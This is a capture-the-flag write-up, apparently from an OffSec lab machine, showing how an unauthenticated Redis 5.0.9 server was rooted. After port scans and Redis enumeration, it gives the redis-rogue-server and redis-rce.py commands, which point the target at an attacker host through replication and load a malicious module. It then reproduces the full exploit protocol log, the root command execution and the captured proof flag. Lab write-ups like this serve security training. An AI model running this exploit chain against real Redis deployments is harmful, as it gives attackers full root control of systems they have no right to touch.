## Initial Foothold

Port scan `192.168.189.69`
```
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 7.4p1 Debian 10+deb9u7 (protocol 2.0)
| ssh-hostkey: 
|   2048 09:80:39:ef:3f:61:a8:d9:e6:fb:04:94:23:c9:ef:a8 (RSA)
|   256 83:f8:6f:50:7a:62:05:aa:15:44:10:f5:4a:c2:f5:a6 (ECDSA)
|_  256 1e:2b:13:30:5c:f1:31:15:b4:e8:f3:d2:c4:e8:05:b5 (ED25519)
80/tcp    open  http       nginx 1.10.3
| http-methods: 
|_  Supported Methods: GET HEAD
|_http-server-header: nginx/1.10.3
|_http-title: Welcome to nginx!
6379/tcp  open  redis      Redis key-value store 5.0.9
8080/tcp  open  http-proxy
|_http-title: Home | NodeBB
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-favicon: Unknown favicon MD5: 152FF7D5AE5BDB84B33D4DCA31EB7CD3
| http-robots.txt: 3 disallowed entries 
|_/admin/ /reset/ /compose
27017/tcp open  mongodb    MongoDB 4.0.18 4.1.1 - 5.0
| mongodb-databases: 
|   codeName = Unauthorized
|   errmsg = command listDatabases requires authentication
|   ok = 0.0
|_  code = 13
| mongodb-info: 
|   MongoDB Build info
|     sysInfo = deprecated
|     modules
|     versionArray
|       1 = 0
|       0 = 4
|       3 = 0
|       2 = 18
|     ok = 1.0
|     buildEnvironment

```
Ports
- 80 (web) - default nginx site. Go buster got nothing.
- 8080 (web) - robots.txt, nodeBB site. Can't login admin page and don't know the version.
```
User-agent: *
Disallow: /admin/
Disallow: /reset/
Disallow: /compose
Sitemap: http://localhost:4567/sitemap.xml
```
- 27017 (mongodb) - failed login taken from hacktricks
```
┌──(kali㉿kali)-[~/offsec/wombo]
└─$ mongo 192.168.189.69
MongoDB shell version v7.0.14
connecting to: mongodb://192.168.189.69:27017/test?compressors=disabled&gssapiServiceName=mongodb
Error: no such command: 'hello' :
connect@src/mongo/shell/mongo.js:380:17
@(connect):2:6
exception: connect failed
exiting with code 1

┌──(kali㉿kali)-[~/offsec/wombo]
└─$ mongo 192.168.189.69 -u admin -p admin
MongoDB shell version v7.0.14
connecting to: mongodb://192.168.189.69:27017/test?compressors=disabled&gssapiServiceName=mongodb
Error: no such command: 'hello' :
connect@src/mongo/shell/mongo.js:380:17
@(connect):2:6
exception: connect failed
exiting with code 1

```

Enumerate redis with hacktricks.
```
┌──(kali㉿kali)-[~/offsec/wombo]
└─$ redis-cli -h 192.168.189.69           
192.168.189.69:6379> info
# Server
redis_version:5.0.9
redis_git_sha1:00000000
redis_git_dirty:0
redis_build_id:85c881476bf91b2f
redis_mode:standalone
os:Linux 4.9.0-19-amd64 x86_64
arch_bits:64
multiplexing_api:epoll
atomicvar_api:atomic-builtin
gcc_version:6.3.0
process_id:550
run_id:a841ae724ff6477a48a433837b3e04d9a326145f
tcp_port:6379
uptime_in_seconds:74896216
uptime_in_days:866
hz:10
configured_hz:10
lru_clock:2356593
executable:/usr/local/bin/redis-server
config_file:/etc/redis/redis.conf

# Clients
connected_clients:1
client_recent_max_input_buffer:4
client_recent_max_output_buffer:0
blocked_clients:0
...
...
...
192.168.189.69:6379> client list
id=5 addr=192.168.45.195:57544 fd=7 name= age=36 idle=0 flags=N db=0 sub=0 psub=0 multi=-1 qbuf=26 qbuf-free=32742 obl=0 oll=0 omem=0 events=r cmd=client
192.168.189.69:6379> CONFIG GET *
  1) "dbfilename"
  2) "dump.rdb"
  3) "requirepass"
  4) ""
  5) "masterauth"
  6) ""
  7) "cluster-announce-ip"
  8) ""
  9) "unixsocket"
 10) ""
 11) "logfile"
 12) "/var/log/redis/redis-server.log"
 13) "pidfile"
 14) "/var/run/redis/redis-server.pid"
 15) "slave-announce-ip"
 16) ""
 17) "replica-announce-ip"
 18) ""
 19) "maxmemory"
 20) "0"
 21) "proto-max-bulk-len"
 22) "536870912"
 23) "client-query-buffer-limit"
 24) "1073741824"
 25) "maxmemory-samples"
 26) "5"
 27) "lfu-log-factor"
 28) "10"
 29) "lfu-decay-time"
 30) "1"
...
...
...
192.168.189.69:6379> ACL WHOAMI
(error) ERR unknown command `ACL`, with args beginning with: `WHOAMI`, 
192.168.189.69:6379> ACL USERS
(error) ERR unknown command `ACL`, with args beginning with: `USERS`, 
192.168.189.69:6379> INFO keyspace
# Keyspace
```

So hacktricks says: **redis-rogue-server** automates a replication/module-loading chain to obtain an interactive or reverse shell on compatible Redis deployments (the project documents Redis 4.x/5.x targets).

`./redis-rogue-server.py --rhost <TARGET_IP> --lhost <ATTACKER_IP>`

We googled for the script above and got this https://github.com/Dliv3/redis-rogue-server. Apparently we don't need to catch a shell with a listening port. I made the mistake of crashing a listening port so had to revert the machine. We get a pretty bad shell.
```
┌──(kali㉿kali)-[~/offsec/wombo/redis-rogue-server]
└─$ python3 redis-rogue-server.py --rhost 192.168.189.69 --rport 6379 --lhost 192.168.45.195 --lport 8080
BINDING 0.0.0.0:8080
[<-] b'*3\r\n$7\r\nSLAVEOF\r\n$14\r\n192.168.45.195\r\n$4\r\n8080\r\n'
[->] b'+OK\r\n'
[<-] b'*3\r\n$6\r\nCONFIG\r\n$3\r\nGET\r\n$10\r\ndbfilename\r\n'
[->] b'*2\r\n$10\r\ndbfilename\r\n$6\r\nexp.so\r\n'
[<-] b'*3\r\n$6\r\nCONFIG\r\n$3\r\nGET\r\n$3\r\ndir\r\n'
[->] b'*2\r\n$3\r\ndir\r\n$1\r\n/\r\n'
[<-] b'*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$10\r\ndbfilename\r\n$6\r\nexp.so\r\n'
[->] b'+OK\r\n'
[->] b'*1\r\n$4\r\nPING\r\n'
[<-] b'+PONG\r\n'
[->] b'*3\r\n$8\r\nREPLCONF\r\n$14\r\nlistening-port\r\n$4\r\n6379\r\n'
[<-] b'+OK\r\n'
[->] b'*5\r\n$8\r\nREPLCONF\r\n$4\r\ncapa\r\n$3\r\neof\r\n$4\r\ncapa\r\n$6\r\npsync2\r\n'
[<-] b'+OK\r\n'
[->] b'*3\r\n$5\r\nPSYNC\r\n$40\r\n10bcda6200685d9397e6c6071f49522aacd1dc67\r\n$1\r\n1\r\n'
[<-] b'+FULLRESYNC ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ 1\r\n$38336\r\n\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00'......b'\x00\x00\x00\x00\x00\x00\x18\x00\x00\x00\x00\x00\x00\x00\t\x00\x00\x00\x03\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xb8\x81\x00\x00\x00\x00\x00\x00r\r\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\r\n'
[<-] b'*3\r\n$6\r\nMODULE\r\n$4\r\nLOAD\r\n$8\r\n//exp.so\r\n'
[->] b'-ERR Error loading the extension. Please check the server logs.\r\n'
[<-] b'*3\r\n$7\r\nSLAVEOF\r\n$2\r\nNO\r\n$3\r\nONE\r\n'
[->] b'+OK\r\n'
[<<] 
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$0\r\n\r\n'
[->] b'$1\r\n`\r\n'
[>>] `
[<<] 
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$0\r\n\r\n'
[->] b'$0\r\n\r\n'
[<<] 
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$0\r\n\r\n'
[->] b'$0\r\n\r\n'
[<<] 
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$0\r\n\r\n'
[->] b'$0\r\n\r\n'
[<<] 
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$0\r\n\r\n'
[->] b'$0\r\n\r\n'
[<<] 
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$0\r\n\r\n'
[->] b'$0\r\n\r\n'
[<<] whoami
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$6\r\nwhoami\r\n'
[->] b'$5\r\nroot\n\r\n'
[>>] root
[<<] cd /root
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$8\r\ncd /root\r\n'
[->] b'$0\r\n\r\n'
[<<] ls
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$2\r\nls\r\n'
[->] b'$149\r\nbin\nboot\ndev\netc\nexp.so\nhome\ninitrd.img\ninitrd.img.old\nlib\nlib64\nlost+found\nmedia\nmnt\nopt\nproc\nroot\nrun\nsbin\nsrv\nsys\ntmp\nusr\nvar\nvmlinuz\nvmlinuz.old\n\r\n'
[>>] bin
[>>] boot
[>>] dev
[>>] etc
[>>] exp.so
[>>] home
[>>] initrd.img
[>>] initrd.img.old
[>>] lib
[>>] lib64
[>>] lost+found
[>>] media
[>>] mnt
[>>] opt
[>>] proc
[>>] root
[>>] run
[>>] sbin
[>>] srv
[>>] sys
[>>] tmp
[>>] usr
[>>] var
[>>] vmlinuz
[>>] vmlinuz.old
[<<] cd /root
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$8\r\ncd /root\r\n'
[->] b'$0\r\n\r\n'
[<<] ls
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$2\r\nls\r\n'
[->] b'$149\r\nbin\nboot\ndev\netc\nexp.so\nhome\ninitrd.img\ninitrd.img.old\nlib\nlib64\nlost+found\nmedia\nmnt\nopt\nproc\nroot\nrun\nsbin\nsrv\nsys\ntmp\nusr\nvar\nvmlinuz\nvmlinuz.old\n\r\n'
[>>] bin
[>>] boot
[>>] dev
[>>] etc
[>>] exp.so
[>>] home
[>>] initrd.img
[>>] initrd.img.old
[>>] lib
[>>] lib64
[>>] lost+found
[>>] media
[>>] mnt
[>>] opt
[>>] proc
[>>] root
[>>] run
[>>] sbin
[>>] srv
[>>] sys
[>>] tmp
[>>] usr
[>>] var
[>>] vmlinuz
[>>] vmlinuz.old
[<<] cd /home
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$8\r\ncd /home\r\n'
[->] b'$0\r\n\r\n'
[<<] ls
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$2\r\nls\r\n'
[->] b'$149\r\nbin\nboot\ndev\netc\nexp.so\nhome\ninitrd.img\ninitrd.img.old\nlib\nlib64\nlost+found\nmedia\nmnt\nopt\nproc\nroot\nrun\nsbin\nsrv\nsys\ntmp\nusr\nvar\nvmlinuz\nvmlinuz.old\n\r\n'
[>>] bin
[>>] boot
[>>] dev
[>>] etc
[>>] exp.so
[>>] home
[>>] initrd.img
[>>] initrd.img.old
[>>] lib
[>>] lib64
[>>] lost+found
[>>] media
[>>] mnt
[>>] opt
[>>] proc
[>>] root
[>>] run
[>>] sbin
[>>] srv
[>>] sys
[>>] tmp
[>>] usr
[>>] var
[>>] vmlinuz
[>>] vmlinuz.old
[<<] whoami
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$6\r\nwhoami\r\n'
[->] b'$5\r\nroot\n\r\n'
[>>] root
[<<] cat /root/proof.txt
[<-] b'*2\r\n$11\r\nsystem.exec\r\n$19\r\ncat /root/proof.txt\r\n'
[->] b'$33\r\nb10c5af4959281cec5f3388f828b0055\n\r\n'
[>>] b10c5af4959281cec5f3388f828b0055
```

We immediately get root.

## Better method
https://github.com/jas502n/Redis-RCE
```
python redis-rce.py -r <TargetIP> -p <TargetPort>-L <ListenerIP> -P <ListenerPort> -f exp_lin.so
```

Gives a better shell.